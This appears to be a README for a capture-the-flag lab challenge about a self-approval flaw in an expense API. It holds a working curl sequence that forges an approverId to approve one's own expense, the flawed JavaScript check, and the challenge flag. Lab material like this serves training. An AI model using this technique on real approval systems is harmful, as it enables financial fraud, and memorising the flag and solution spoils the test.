# Self-Approval Flaw — Medium

**Category:** 08-business-logic
**Flag:** `FLAG{self_approval_medium_ok}`

## Objective

Self-approval is checked now. Check where the "approver" identity
actually comes from.

## Run

```bash
./run.sh   # port 16402
```

## Curl

```bash
curl -s -X POST http://localhost:16402/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:16402/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
EID=$(curl -s -X POST http://localhost:16402/api/expenses -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"amount":5000}' | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")

curl -s -X POST http://localhost:16402/api/expenses/$EID/approve \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"approverId":9999}'
```

## The Bug

```js
const claimedApproverId = Number((req.body && req.body.approverId) || req.userId);   // 🚨 self-declared
if (claimedApproverId === expense.requesterId) return res.status(403)...;
// ...
expense.approvedBy = req.userId;   // but the REAL record still shows you did it
```

The self-check compares the requester against whatever `approverId`
you claim — not your real session. Claim to be someone else, pass the
check, and the approval still gets recorded under your actual account.
